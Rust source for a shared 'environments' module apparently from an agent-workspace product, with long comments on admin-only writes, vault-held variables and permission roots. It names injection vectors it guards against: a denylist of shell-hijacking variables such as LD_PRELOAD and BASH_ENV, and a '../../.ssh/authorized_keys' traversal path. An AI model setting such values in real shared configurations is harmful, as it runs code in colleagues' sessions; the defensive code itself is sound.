//! Environments: what a session starts *with*, as against what it is and who
//! can reach it.
//!
//! | | asks | answered by |
//! | --- | --- | --- |
//! | Directory | who can reach this | the path's first two labels |
//! | Project | what this belongs with | `workspaces.project_id` |
//! | Environment | what this starts with | `projects.environment_id` |
//!
//! Until now the only answer to the third was the repository a workspace was
//! cut from, and `repos` is personal in the strong sense — two people on one
//! codebase hold two rows, two setup scripts and two sets of variables that
//! drift apart. An environment is the shared answer: a named, persisted thing
//! a project points at, so every session started in that project begins the
//! same way for everybody.
//!
//! An environment is **Placed** — see `docs/paths-and-ownership.md`. It has a
//! path, so [`filed_where`] is what decides who may see one, and nothing here
//! invents a second way to answer that. It is filed under an existing root and
//! never creates one: `u.kevin.acme_ci` is three labels, so
//! `subpath(path, 0, 2)` is `u.kevin`.
//!
//! ## Everything writable here is executable, so everything writable here is
//! `admin`
//!
//! This is the one way this module differs from [`crate::projects`], which it
//! is otherwise modelled on line for line, and it is not a stylistic choice.
//!
//! The worker runs a setup script under `sh -lc` — a login shell — so an
//! author who can set `BASH_ENV`, `NODE_OPTIONS`, `LD_PRELOAD`,
//! `DYLD_INSERT_LIBRARIES`, `PYTHONSTARTUP` or `GIT_SSH_COMMAND` on a shared
//! environment runs their code in a colleague's session, with no setup script
//! involved at all. A variable *name* is therefore the same kind of thing as a
//! grant.
//!
//! **Those six names are refused now**, which is `ft_core::dotenv::check`'s
//! denylist and not this module's doing — it is asked at the write and asked
//! again by the resolver, because the vault route below does not pass through
//! either. It does not make the level below a formality: a denylist is the
//! names somebody has thought of, and the setup script is executable outright
//! and on no list at all. [`Starting::setup`] is what now carries it to the
//! worker that runs it, which is why the `admin` above is the whole of what
//! stands between an author and a colleague's machine.
//!
//! The consequence, written here because it is the rule every method below
//! obeys:
//!
//! * **a read takes `Viewer`** — [`Environments::one`], [`Environments::visible`];
//! * **every write takes `Admin`** — [`Environments::one_to_change`],
//!   [`Environments::change`], [`Environments::set_repos`],
//!   [`Environments::delete`], and [`Environments::select`], which is a
//!   project's pointer at one;
//! * **creating one inside a directory takes `Admin` there**, checked in
//!   [`Environments::create`] rather than left to a handler.
//!
//! `Writer` is deliberately not a level any method *in this module* uses.
//! Values may one day be writable lower down — that is a separate route over
//! the vault and a separate decision — but names may not, and a method here
//! that took `Writer` would be the window this rule exists to close.
//!
//! ## The two routes that do not pass through this module, and where they are
//! held
//!
//! **Everything above is about this module's own methods.** An earlier
//! version of this doc claimed there was "no version of this that is
//! reachable by a writer" and then, correcting that, recorded two routes to
//! this table and its vault scope that no method here is on. Both were open
//! while nothing could create an environment or return an id. The endpoints
//! are what supply that caller, so they are also what closed them, and the
//! correction is recorded rather than quietly removed because the floor a
//! reader builds on is whichever of these three states the doc describes.
//!
//! * **filing is checked at a lower level than the methods above**, on a path
//!   shared by every filable kind, so the `admin` in [`Environments::create`]
//!   narrowed one door of two. The other is now
//!   [`crate::access::FiledKind::filing_level`], a **per-kind requirement on
//!   that shared path**: filing an `Environment` takes admin on the
//!   destination, matching every method here, and no other kind's level moved.
//!   `api::access::file_items` asks it per item;
//! * **the generic credential-writing route was not scope-aware**, so the
//!   `environment:` scope was not private to this module the way its table is.
//!   Two things hold it now. `api::secrets::replace_secret` will not *create*
//!   a row in a scope that names a resource rather than a kind of credential —
//!   [`crate::vault::names_a_resource`] is the test — and
//!   [`crate::access::Access::transfer_in`] re-seals only the rows sealed
//!   against the root an environment is leaving, so what moves with one is
//!   what this module's own route put there;
//! * **`api::secrets::reveal_secret` reads one back, and that is deliberate.**
//!   It is the one route in the product that hands a stored value back, it
//!   writes a `Reveal` into the access log before it answers, and the
//!   Environment variables list uses it — a credential nobody can inspect is
//!   one nobody can verify. `api::secrets::reaching` is the level: **admin on
//!   the environment**, the same as every write here, because the value is
//!   already obtainable at that level by pointing a project at this
//!   environment and starting a session, and a logged route to something admin
//!   already had is the whole of what this adds. A reveal at `writer` would
//!   not be — it would reach what runs in somebody else's session, which is the
//!   thing the cap on `set_exception` exists to prevent.
//!
//! **Why the first matters more here than for its siblings.** `Environment` is
//! the **first filable kind carrying anything executable** — the setup script
//! and the variable names argued about above. The other kinds on that list are
//! workspaces, machines, agent accounts, secrets, skills, roles, teams and
//! projects, and for those a lower filing level is a question about
//! disclosure. For this one the argument at the top of this module makes it a
//! question about code execution. The shared line was defensible when it was
//! written; it is this kind that changes what it costs.
//!
//! **An exception cannot reach it either**, and that falls out rather than
//! being arranged: `Access::set_exception` caps `extra_perms` at `writer`, so
//! the fourth route in can let somebody *see* an environment and point their
//! own project at it, and can never let them change what runs in anybody
//! else's.
//!
//! ## The variables are not here
//!
//! **The secret is never in the table; the table holds a vault key.** An
//! environment's variables are Attached vault secrets at [`env_scope`] —
//! `environment:<id>`, `path IS NULL` — the shape a repository's variables
//! have at `repo:<id>` today. Nothing in this module reads or writes a value;
//! `Access::transfer` is what moves them when the environment changes hands,
//! which is the one place a thing changes hands.
//!
//! ## Absent, not refused
//!
//! An environment somebody holds no grant on is `None`, which a handler turns
//! into a 404. Telling them it exists is itself something they were not meant
//! to learn.

use anyhow::{Context, Result};
use serde::{Deserialize, Serialize};
use sqlx::Row;
use utoipa::ToSchema;

use crate::access::{filed_where, Level};
// **Not a second `Root`.** An environment's root is a project's root, and the
// note on that type says why a third file spelling `u.<slug>` by hand is how
// two spellings of one thing start disagreeing.
pub use crate::projects::Root;

/// How long a description may be. A project's limit, because it is a project's
/// field: two lines in a form, and short enough that nobody pastes a document
/// into something the list renders on one line.
const DESCRIPTION_LIMIT: usize = 500;

/// How long a setup script may be.
///
/// Generous — a real one installs a toolchain and seeds a database — and
/// bounded, because this is run by a worker and an unbounded column is an
/// unbounded thing to hand a shell. `repos.setup` has no limit, which is the
/// older shape rather than the considered one.
const SETUP_LIMIT: usize = 16_000;

/// The most repositories one environment may bring.
///
/// Each is a clone and a worktree on somebody's machine. A number rather than
/// nothing, because the list is written in one request and a thousand entries
/// is a session nobody can start.
const REPO_LIMIT: usize = 16;

/// Where an environment's variables live in the vault.
///
/// By id rather than by name: a name is free text and changes, and these end
/// up in a URL path on the way to being revealed. The same shape
/// `api::repos::env_scope` uses for a repository's.
///
/// **Attached.** The rows this addresses have `path IS NULL` and belong to the
/// environment, so they are never filed on their own and never appear in a
/// directory's contents. `Access::transfer` is what takes them with it.
pub fn env_scope(id: &ft_core::EnvironmentId) -> String {
    format!("environment:{id}")
}

/// The same, for an id that is already a string — which is what
/// `Access::transfer_in` is handed.
pub fn env_scope_of(id: &str) -> String {
    format!("environment:{id}")
}

/// An environment, as the list reads it.
#[derive(Debug, Clone, Serialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct Environment {
    pub id: ft_core::EnvironmentId,
    /// Slashes on the wire, dots in the database — `ft_core::ResourcePath` is
    /// the only place either spelling is written by hand.
    pub path: String,
    pub name: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
    /// What runs before the agent does, or nothing.
    ///
    /// Returned to a reader at `Viewer`, which is deliberate: a shared setup
    /// script runs on your machine in your name, and somebody who can be
    /// handed it is somebody who should be able to read it first. It is the
    /// *writing* of it that is `admin`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub setup: Option<String>,
    /// Where the variables are written inside the workspace, or nothing.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub env_file: Option<String>,
    /// The repositories it brings, in the order they are checked out.
    pub repos: Vec<ft_core::RepoId>,
    /// The names of the variables it holds, **never the values**.
    ///
    /// Derived per request from the vault rather than stored, exactly as
    /// `ft_core::Repo::env` is: a screen that says what a session will bring
    /// has no business opening any of them, and one route in the whole
    /// product hands a value back. How many an environment holds is the
    /// length of this, so there is no count beside it to disagree with it.
    pub variables: Vec<String>,
    /// How many projects point at it. Zero is an ordinary answer: an empty
    /// environment is one you made before you pointed anything at it.
    ///
    /// **Counted through [`filed_where`], like every other read.** An
    /// exception is written on one row, so an environment and the projects
    /// pointing at it do not have the same audience — a bare `count(*)` would
    /// tell somebody named on the environment alone how many projects they
    /// cannot open. They are told zero, which is how many of them they could.
    pub projects: i64,
    /// Whether the person asking may change any of it: the script, the
    /// variables, the repositories, the name.
    ///
    /// **Not `may_write`.** Everything writable on an environment is
    /// executable in somebody else's session, so the level is `admin` rather
    /// than `writer`, and a field called `mayWrite` beside a project's
    /// `mayWrite` would read as the same question answered at the same level.
    pub may_administer: bool,
    pub created_at: chrono::DateTime<chrono::Utc>,
    pub updated_at: chrono::DateTime<chrono::Utc>,
}

/// An environment somebody is making.
#[derive(Debug, Clone, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct NewEnvironment {
    pub name: String,
    #[serde(default)]
    pub description: Option<String>,
    /// Which directory to file it in, and therefore who will be able to see
    /// it — and whose sessions will run what is in it.
    ///
    /// Omit for your own space. Naming one files it at the one moment when
    /// nobody has to be told it changed hands, exactly as `NewProject`'s own
    /// `directory_id` does — and **takes `admin` on that directory**, which
    /// [`Environments::create`] checks rather than trusting a caller to.
    ///
    /// Born there rather than made and then moved: an environment's path is
    /// its identity and names are unique per root, so creating one in the
    /// wrong place and transferring it would check the name against a root it
    /// was never meant to be in.
    #[serde(default)]
    pub directory_id: Option<ft_core::DirectoryId>,
}

/// What an edit may change.
///
/// **Not the path.** Renaming an environment changes what people read and must
/// never rewrite the label in the path, for the same reason renaming a
/// directory does not: a path is an identity, and rewriting one moves
/// everything that found it there. `ft_core::slug` runs once, at creation.
///
/// **And not the repositories**, which are [`Environments::set_repos`]. A list
/// and four scalars in one payload means "leave it alone" and "empty it" are
/// the same absent field, and emptying the list of a shared environment is not
/// something to do by omission.
#[derive(Debug, Clone, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct EnvironmentEdit {
    pub name: String,
    #[serde(default)]
    pub description: Option<String>,
    /// A shell command, or an empty string to run nothing.
    #[serde(default)]
    pub setup: Option<String>,
    /// Where to write the variables in the workspace, or an empty string for
    /// no file at all.
    #[serde(default)]
    pub env_file: Option<String>,
}

/// Why a write was refused, in a sentence somebody can act on.
///
/// The same shape `projects::Refused` has and for the same reason: these come
/// back through the API as a 400 carrying the sentence, and the sentence is
/// what the form puts under the field.
#[derive(Debug)]
pub struct Refused(pub String);

impl std::fmt::Display for Refused {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.0)
    }
}

impl std::error::Error for Refused {}

// ── what a session starts with ──────────────────────────────────────────

/// One repository an environment brings, as the resolver needs it.
///
/// **By remote, which is the part of it that is shared.** `environment_repos`
/// names a `repos` row, and `repos` is personal and unique on
/// `(org_id, remote, path)` — so two people on one codebase hold two rows, and
/// an environment shared through a directory names whichever of them its author
/// happened to have. The row is therefore the author's answer to "which
/// codebase", not an instruction to clone *that row*: everything else hanging
/// off a `repos` row is its owner's — their setup script, their default branch,
/// and their variables at `repo:<id>`.
///
/// So this carries the remote, and the resolver looks that up as the person
/// starting the session. See the migration's note on the column, which reaches
/// the same conclusion from the other end.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Brought {
    pub remote: String,
    /// `acme/web`, for a sentence about a repository somebody has to connect.
    pub slug: String,
}

/// What every session started in a project begins with.
///
/// Values are not here. An environment's variables are vault rows at
/// [`env_scope`] and this module reads none of them — see the module header.
#[derive(Debug, Clone)]
pub struct Starting {
    pub id: ft_core::EnvironmentId,
    /// For a sentence naming what a session was about to start with, and for
    /// the two events the worker emits about its setup script.
    pub name: String,
    /// Where the variables go inside a checkout, or nothing.
    pub env_file: Option<String>,
    /// What runs in the workspace before the agent does, or nothing.
    ///
    /// **Read here, and run by the worker.** This used to be the one column
    /// this resolver deliberately left alone, on the grounds that there was no
    /// workspace-level setup in the protocol — so an author could write a
    /// script, save it, and nothing would ever run it.
    /// `ft_proto::WorkspaceSetup` is that protocol change, and this is the
    /// column it carries.
    ///
    /// Blank is nothing: `check_setup` stores `None` for an empty script, and
    /// a row written before it did is still read as nothing rather than as a
    /// shell invoked on an empty string.
    pub setup: Option<String>,
    /// The repositories it brings, in the order they are checked out.
    pub brings: Vec<Brought>,
}

/// The three answers to "what does this project start its sessions with".
///
/// Three rather than an `Option`, because the third is not a kind of nothing.
/// A project pointing at an environment the asker cannot read has to be told
/// apart from a project pointing at none: the first is a session that would
/// come up missing the variables and repositories somebody configured it to
/// have, and starting one of those quietly is the failure this whole object
/// exists to prevent.
#[derive(Debug, Clone)]
pub enum Starts {
    /// No such project as far as this person is concerned, or it points at no
    /// environment. Both are the session every project started before
    /// environments existed.
    Nothing,
    /// This.
    With(Starting),
    /// The project points at one, and this person cannot read it.
    ///
    /// Reachable by one route: `Access::set_exception` names a single row, so
    /// somebody can hold a grant on a project without holding one on the root
    /// it is filed in — and D3 puts the environment at that root. Also, for a
    /// statement, by a transfer that is moving the environment out from under
    /// it right now, which clears the pointer a moment later.
    Unreadable,
}

fn no(what: impl Into<String>) -> anyhow::Error {
    anyhow::Error::new(Refused(what.into()))
}

/// A name somebody typed, trimmed, or a sentence saying why not.
fn check_name(name: &str) -> Result<String> {
    let name = name.trim();
    if name.is_empty() {
        return Err(no("an environment needs a name"));
    }
    if name.chars().count() > 80 {
        return Err(no("that name is too long"));
    }
    Ok(name.to_string())
}

/// A description, trimmed, with empty meaning none.
fn check_description(description: Option<&str>) -> Result<Option<String>> {
    let Some(text) = description.map(str::trim).filter(|d| !d.is_empty()) else {
        return Ok(None);
    };
    if text.chars().count() > DESCRIPTION_LIMIT {
        return Err(no(format!(
            "keep the description under {DESCRIPTION_LIMIT} characters"
        )));
    }
    Ok(Some(text.to_string()))
}

/// A setup script, trimmed, with empty meaning none.
fn check_setup(setup: Option<&str>) -> Result<Option<String>> {
    let Some(text) = setup.map(str::trim).filter(|s| !s.is_empty()) else {
        return Ok(None);
    };
    if text.chars().count() > SETUP_LIMIT {
        return Err(no(format!(
            "keep the setup script under {SETUP_LIMIT} characters"
        )));
    }
    Ok(Some(text.to_string()))
}

/// Where the variables go inside the workspace, or none.
///
/// **A path out of the workspace is not a path in it.** The worker joins this
/// onto the worktree, and `../../.ssh/authorized_keys` would be joined just as
/// happily. The same check `api::repos::update_repo` makes, said here because
/// this is where this column is written.
fn check_env_file(file: Option<&str>) -> Result<Option<String>> {
    let Some(path) = file.map(str::trim).filter(|p| !p.is_empty()) else {
        return Ok(None);
    };
    if path.starts_with('/') || path.split('/').any(|part| part == "..") {
        return Err(no(
            "the file goes somewhere inside the workspace — a relative path with no `..`",
        ));
    }
    Ok(Some(path.to_string()))
}

/// What every read of an environment selects.
///
/// A function rather than a `const` because the predicate needs the person,
/// and `$1` is the person's id in every caller — the convention the whole
/// module binds by.
fn columns(person: usize, org: usize) -> String {
    format!(
        "e.id, e.path::text AS path, e.name, e.description, e.setup, e.env_file, \
         e.created_at, e.updated_at, \
         COALESCE((SELECT array_agg(r.repo_id ORDER BY r.position) \
                     FROM environment_repos r \
                    WHERE r.environment_id = e.id AND r.org_id = ${org}), \
                  ARRAY[]::text[]) AS repos, \
         (SELECT count(*) FROM projects p \
           WHERE p.environment_id = e.id AND p.org_id = ${org} AND {visible}) AS projects",
        visible = filed_where("p", person, org, Level::Viewer),
    )
}

#[derive(Clone)]
pub struct Environments {
    pool: crate::db::Pool,
    /// Which organisation the `projects` and `environment_repos` reads below
    /// belong to. See [`crate::org::Home`].
    home: crate::org::Home,
}

impl Environments {
    pub fn new(pool: crate::db::Pool) -> Self {
        Self {
            pool,
            home: crate::org::Home::default(),
        }
    }

    /// The same reads and writes, keyed to an organisation somebody has
    /// resolved.
    ///
    /// **Both halves move, and leaving either behind is a defect that does not
    /// crash.** The [`crate::org::Home`] decides the `WHERE org_id = $1` the
    /// methods below bind; the pool key decides which organisation the
    /// row-level-security policies are set to. A handle whose filter says B
    /// and whose key says A answers nothing; one whose key says A and whose
    /// statement has no filter hands back A's rows.
    pub fn as_org(&self, org: &crate::org::Org) -> Self {
        Self {
            pool: self.pool.as_org(org.as_str()),
            home: crate::org::Home::fixed(org.clone()),
        }
    }

    /// The pool these statements run through, for the one test that has to ask
    /// what a careless statement would see. See `Projects::pool`.
    #[cfg(test)]
    pub(crate) fn pool(&self) -> &crate::db::Pool {
        &self.pool
    }

    /// The pool, **keyed to the organisation a request resolved**.
    fn acting_in(&self, org: &crate::org::Org) -> crate::org::Scoped {
        crate::org::Scoped::new(&self.pool, org.clone())
    }

    async fn scoped(&self) -> Result<crate::org::Scoped> {
        self.home.scoped(&self.pool).await
    }

    // ── reading ─────────────────────────────────────────────────────────

    /// Every environment this person may see. `Viewer`.
    pub async fn visible(&self, person: &str) -> Result<Vec<Environment>> {
        let scoped = self.scoped().await?;
        let sql = format!(
            "SELECT {columns}, {admin} AS may_administer \
               FROM environments e WHERE {visible} ORDER BY lower(e.name)",
            columns = columns(1, 2),
            visible = filed_where("e", 1, 2, Level::Viewer),
            admin = filed_where("e", 1, 2, Level::Admin),
        );
        let rows = sqlx::query(&sql)
            .bind(person)
            .bind(scoped.org_id())
            .fetch_all(scoped.pool())
            .await
            .context("reading the environments somebody can see")?;
        rows.into_iter().map(read).collect()
    }

    /// One environment, to look at. `Viewer`.
    pub async fn one(&self, person: &str, id: &str) -> Result<Option<Environment>> {
        self.fetch(person, id, Level::Viewer).await
    }

    /// One environment, to change. **`Admin`.**
    ///
    /// Separate from [`Self::one`] rather than a level argument, so a handler
    /// about to rewrite a setup script cannot pass the read — the second
    /// mistake in §8 of the ADR is a mutation that went through one.
    pub async fn one_to_change(&self, person: &str, id: &str) -> Result<Option<Environment>> {
        self.fetch(person, id, Level::Admin).await
    }

    async fn fetch(&self, person: &str, id: &str, at_least: Level) -> Result<Option<Environment>> {
        let scoped = self.scoped().await?;
        let sql = format!(
            "SELECT {columns}, {admin} AS may_administer \
               FROM environments e WHERE e.id = $2 AND {visible}",
            columns = columns(1, 3),
            visible = filed_where("e", 1, 3, at_least),
            admin = filed_where("e", 1, 3, Level::Admin),
        );
        sqlx::query(&sql)
            .bind(person)
            .bind(id)
            .bind(scoped.org_id())
            .fetch_optional(scoped.pool())
            .await
            .context("reading an environment")?
            .map(read)
            .transpose()
    }

    // ── writing ─────────────────────────────────────────────────────────

    /// A new environment, at the root it was asked for.
    ///
    /// `<root>.<slug of the name>`, built with `ft_core::slug` because
    /// `'Acme CI'::ltree` is a syntax error and not a slow query. Three labels
    /// either way, so the permission root is still `u.<them>` or
    /// `d.<directory>` and this has created none of its own.
    ///
    /// **A directory root is checked here, at `admin`, and not by the
    /// caller.** This is where this diverges from `Projects::create`, which
    /// takes its root as already authorised and lets `api::projects` ask for
    /// `Writer`. Everything an environment holds runs in somebody else's
    /// session, so a writer who could create one inside a shared directory
    /// would be a writer who can hand the directory's members a shell command
    /// — and "the handler checks" is a rule that holds until the second
    /// handler. It is one grant read, through `access::level_on_in`, which is
    /// the same question `api::access::may_share` asks before a move.
    pub async fn create(
        &self,
        org: &crate::org::Org,
        person: &str,
        where_: &Root,
        new: &NewEnvironment,
    ) -> Result<ft_core::EnvironmentId> {
        let name = check_name(&new.name)?;
        let description = check_description(new.description.as_deref())?;
        let id = ft_core::EnvironmentId::new();
        let root = where_.to_ltree();

        if let Root::Directory { slug, name: whose } = where_ {
            self.must_administer(org, person, slug, whose).await?;
        }

        // Asked before the insert so a refusal names the environment they
        // already have rather than a path they never typed. The unique index
        // is what decides; this is what makes the answer readable.
        if self.named(&root, &name).await? {
            return Err(no(taken(where_.whose(), &name)));
        }

        let base = ft_core::slug(&name);
        let tail = &id.as_str()[id.as_str().len().saturating_sub(8)..];
        // Two attempts, for `Projects::create`'s reason: names collide on a
        // slug without colliding on a name, and the ADR's answer to that is a
        // discriminator rather than a refusal.
        for leaf in [base.clone(), format!("{base}_{tail}")] {
            let path = where_.with(&leaf);
            let done = sqlx::query(
                "INSERT INTO environments (id, org_id, name, description, path, created_by) \
                 VALUES ($1, $2, $3, $4, $5::ltree, $6) ON CONFLICT DO NOTHING",
            )
            .bind(id.as_str())
            .bind(org.as_str())
            .bind(&name)
            .bind(&description)
            .bind(path.to_ltree())
            .bind(person)
            .execute(self.acting_in(org).pool())
            .await
            .context("creating an environment")?;
            if done.rows_affected() == 1 {
                return Ok(id);
            }
        }

        // A discriminated path cannot collide, so reaching here means the name
        // index refused between the check above and now. Same sentence.
        Err(no(taken(where_.whose(), &name)))
    }

    /// Rename an environment, or change what it does. **`Admin`.**
    ///
    /// **The path is not touched.** `updated_at` moves; `path` does not, and
    /// `…/acme_ci` outlives every rename of `Acme CI`.
    ///
    /// `false` when there is nothing here they may change, which the handler
    /// turns into a 404 rather than a 403.
    pub async fn change(
        &self,
        person: &str,
        person_slug: &str,
        id: &str,
        edit: &EnvironmentEdit,
    ) -> Result<bool> {
        let Some(environment) = self.one_to_change(person, id).await? else {
            return Ok(false);
        };
        let name = check_name(&edit.name)?;
        let description = check_description(edit.description.as_deref())?;
        let setup = check_setup(edit.setup.as_deref())?;
        let env_file = check_env_file(edit.env_file.as_deref())?;

        // Whose root this is, resolved once and used by both refusals below:
        // the one this check makes, and the one the index makes if somebody
        // takes the name between the two.
        let root = root_of(&environment.path);
        let whose = self.subject(&root, person_slug).await;
        // Only when the name actually moves. Saving a script without touching
        // the name must not refuse on the environment's own row.
        if !name.eq_ignore_ascii_case(&environment.name) && self.named(&root, &name).await? {
            return Err(no(taken(whose.as_deref(), &name)));
        }

        // **Absent means cleared, and that is the opposite of
        // `api::repos::update_repo`.** There both fields are optional and
        // absent means "leave it alone", because that form edits one at a
        // time. This is one editor saving one environment, and a script that
        // survived a save because a field was dropped on the way is a shell
        // command running in a colleague's session that somebody believes they
        // removed. The read above is the whole current state, so a caller that
        // wants to keep a field sends it back.
        sqlx::query(
            "UPDATE environments \
                SET name = $2, description = $3, setup = $4, env_file = $5, updated_at = now() \
              WHERE id = $1",
        )
        .bind(id)
        .bind(&name)
        .bind(&description)
        .bind(&setup)
        .bind(&env_file)
        .execute(&self.pool)
        .await
        .map_err(|e| {
            if e.as_database_error()
                .is_some_and(|d| d.is_unique_violation())
            {
                no(taken(whose.as_deref(), &name))
            } else {
                anyhow::Error::new(e).context("writing an environment")
            }
        })?;
        Ok(true)
    }

    /// Replace the repositories an environment brings, in order. **`Admin`.**
    ///
    /// Whole-list rather than add-and-remove: the order is part of the answer
    /// — the first checkout is the one the agent starts in — and two endpoints
    /// that each move one row cannot express a reorder without a third.
    ///
    /// Every id has to be a repository this organisation holds. A row that is
    /// not is refused rather than skipped: a list silently shorter than the
    /// one somebody sent is a session that quietly does not have the codebase
    /// in it.
    pub async fn set_repos(
        &self,
        person: &str,
        id: &str,
        repos: &[ft_core::RepoId],
    ) -> Result<bool> {
        if repos.len() > REPO_LIMIT {
            return Err(no(format!(
                "an environment brings at most {REPO_LIMIT} repositories"
            )));
        }
        let mut seen = std::collections::HashSet::new();
        for repo in repos {
            if !seen.insert(repo.as_str()) {
                return Err(no(
                    "That list has the same repository in it twice. A workspace checks one \
                     out once.",
                ));
            }
        }

        let scoped = self.scoped().await?;
        let mut tx = scoped.pool().begin().await?;

        // The environment, held still, at `admin`. Inside the transaction for
        // `Projects::assign`'s reason: a transfer of this row takes the same
        // lock, and reading its path on a second connection is reading it
        // before the lock.
        let found: Option<String> = sqlx::query_scalar(&format!(
            "SELECT e.id FROM environments e \
              WHERE e.id = $2 AND e.org_id = $3 AND {admin} FOR UPDATE",
            admin = filed_where("e", 1, 3, Level::Admin),
        ))
        .bind(person)
        .bind(id)
        .bind(scoped.org_id())
        .fetch_optional(&mut *tx)
        .await
        .context("holding an environment still while its repositories change")?;
        if found.is_none() {
            return Ok(false);
        }

        sqlx::query("DELETE FROM environment_repos WHERE environment_id = $1 AND org_id = $2")
            .bind(id)
            .bind(scoped.org_id())
            .execute(&mut *tx)
            .await
            .context("clearing an environment's repositories")?;

        for (position, repo) in repos.iter().enumerate() {
            // **The organisation is on both sides of the insert**, and the
            // `SELECT` is what makes a repository id from somewhere else
            // write nothing rather than write a row. An id is a ULID and
            // cannot collide, so this is the defence in depth
            // `docs/org-scoping.md` asks of a write by id.
            let done = sqlx::query(
                "INSERT INTO environment_repos (environment_id, position, repo_id, org_id) \
                 SELECT $1, $2, r.id, $4 FROM repos r WHERE r.id = $3 AND r.org_id = $4",
            )
            .bind(id)
            .bind(position as i32)
            .bind(repo.as_str())
            .bind(scoped.org_id())
            .execute(&mut *tx)
            .await
            .context("writing an environment's repositories")?;
            if done.rows_affected() != 1 {
                return Err(no(
                    "One of those repositories is not connected here any more. Reload and \
                     choose again.",
                ));
            }
        }

        sqlx::query("UPDATE environments SET updated_at = now() WHERE id = $1")
            .bind(id)
            .execute(&mut *tx)
            .await?;

        tx.commit().await?;
        Ok(true)
    }

    /// Delete an environment. **`Admin`**, like changing one.
    ///
    /// **It does not have to be unused, and that is deliberate.** A project
    /// references an environment by `id`, never by path, so nothing can
    /// dangle — `on delete set null` on `projects.environment_id` releases
    /// them, in the database, where no code path can forget it. Nothing in
    /// those projects stops and none of them move; their next session starts
    /// the way it did before the environment existed.
    ///
    /// **What the database cannot release is the vault.** The variables at
    /// [`env_scope`] have no foreign key to this row — a secret is addressed
    /// by `(scope, name, owner)` and there is nothing for a cascade to hang
    /// off — so they are forgotten here, by scope, before the row goes. A
    /// caller with no vault cannot delete one, which is the signature saying
    /// so.
    pub async fn delete(
        &self,
        vault: &crate::vault::Vault,
        person: &str,
        id: &str,
    ) -> Result<bool> {
        let scoped = self.scoped().await?;
        let sql = format!(
            "DELETE FROM environments e WHERE e.id = $2 AND e.org_id = $3 AND {admin} \
             RETURNING e.name",
            admin = filed_where("e", 1, 3, Level::Admin),
        );
        let gone: Option<String> = sqlx::query_scalar(&sql)
            .bind(person)
            .bind(id)
            .bind(scoped.org_id())
            .fetch_optional(scoped.pool())
            .await
            .context("deleting an environment")?;
        let Some(name) = gone else {
            return Ok(false);
        };

        // After the delete rather than before it: if the row will not go, the
        // variables must not either. Each `forget` writes to the access log,
        // which is what is left to notice a set of credentials disappearing.
        let scope = env_scope_of(id);
        for held in vault
            .names_in(scoped.org())
            .await?
            .into_iter()
            .filter(|held| held.scope == scope)
        {
            vault
                .forget(
                    crate::vault::Key::of(scoped.org(), &scope, &held.name, &held.owner),
                    &format!("the environment {name} was deleted"),
                )
                .await?;
        }
        Ok(true)
    }

    // ── what a project starts with ──────────────────────────────────────

    /// Point a project at an environment. **`Admin` on the project.**
    ///
    /// **D3 — a project may only point at an environment under its own
    /// permission root**, which is the single most important line here:
    ///
    /// ```text
    /// subpath(environment.path, 0, 2) = subpath(project.path, 0, 2)
    /// ```
    ///
    /// Without it a project filed in `d.backend` could carry an
    /// `environment_id` pointing at `u.kevin.acme_ci`, and every session in
    /// that project would run Kevin's setup script and Kevin's variables under
    /// a name nobody in Backend can open, audit or change. An environment's
    /// audience is a superset of its projects' **by construction** rather than
    /// by a predicate somebody has to remember to paste in.
    ///
    /// **Written in its general form on purpose.** `subpath(…, 0, 2)` on both
    /// sides, not a test for "the same directory" — that is what made the same
    /// rule on projects correct the day a project could be filed in a
    /// directory, rather than a security bug that had been invisible until
    /// then.
    ///
    /// The rule is in the `WHERE` of the statement that does the write, not
    /// only in the checks above it: the checks exist to say *which* thing was
    /// in the way, and the statement is what cannot be raced.
    ///
    /// **And it takes the environment's row lock first**, for the reason
    /// `Projects::assign` takes a project's: `Access::transfer` moves an
    /// environment holding `FOR UPDATE` on it, and without the matching lock
    /// this could read the *old* path under `READ COMMITTED`, pass D3 against
    /// a root the environment was one statement from leaving, and commit a
    /// pointer across two roots a moment after the transfer existed to make
    /// that impossible.
    ///
    /// **`Admin` on the project, `Viewer` on the environment**, and D3 makes
    /// those the same level in every case that gets this far: the two rows are
    /// under one permission root by the time the write happens, so admin on
    /// the project *is* admin on the environment. The asymmetry is written out
    /// anyway, because it is what a reader would otherwise have to derive, and
    /// because the day somebody relaxes D3 is the day it stops being true.
    pub async fn select(&self, person: &str, project: &str, environment: &str) -> Result<bool> {
        // Asked separately so a refusal can say which of the two was in the
        // way. Both are `None` to somebody with no grant, which the handler
        // turns into a 404 rather than a 403.
        let Some(here) = self.project_root(person, project).await? else {
            return Ok(false);
        };

        let scoped = self.scoped().await?;
        let mut tx = scoped.pool().begin().await?;
        let found: Option<(String, String)> = sqlx::query_as(&format!(
            "SELECT e.name, e.path::text FROM environments e \
              WHERE e.id = $2 AND e.org_id = $3 AND {visible} FOR UPDATE",
            visible = filed_where("e", 1, 3, Level::Viewer),
        ))
        .bind(person)
        .bind(environment)
        .bind(scoped.org_id())
        .fetch_optional(&mut *tx)
        .await
        .context("holding an environment still while a project points at it")?;
        let Some((name, path)) = found else {
            return Ok(false);
        };

        let theirs = stored_root(&path);
        if here != theirs {
            return Err(no(elsewhere(&name, &theirs, &here)));
        }

        // **Both sides of the join, not only the project.** A path's first two
        // labels name a permission root, and roots are built from slugs that
        // are unique per organisation rather than across the installation — so
        // `subpath(e.path, 0, 2) = subpath(p.path, 0, 2)` can be true of two
        // rows in different organisations. Saying it of each row is what makes
        // the comparison mean what it reads as.
        let sql = format!(
            "UPDATE projects p SET environment_id = e.id FROM environments e \
              WHERE p.id = $2 AND e.id = $3 \
                AND p.org_id = $4 AND e.org_id = $4 \
                AND subpath(e.path, 0, 2) = subpath(p.path, 0, 2) \
                AND {administers} AND {visible}",
            administers = filed_where("p", 1, 4, Level::Admin),
            visible = filed_where("e", 1, 4, Level::Viewer),
        );
        let done = sqlx::query(&sql)
            .bind(person)
            .bind(project)
            .bind(environment)
            .bind(scoped.org_id())
            .execute(&mut *tx)
            .await
            .context("pointing a project at an environment")?;
        tx.commit().await?;
        Ok(done.rows_affected() == 1)
    }

    /// Take a project back to starting with nothing. **`Admin` on the
    /// project.**
    ///
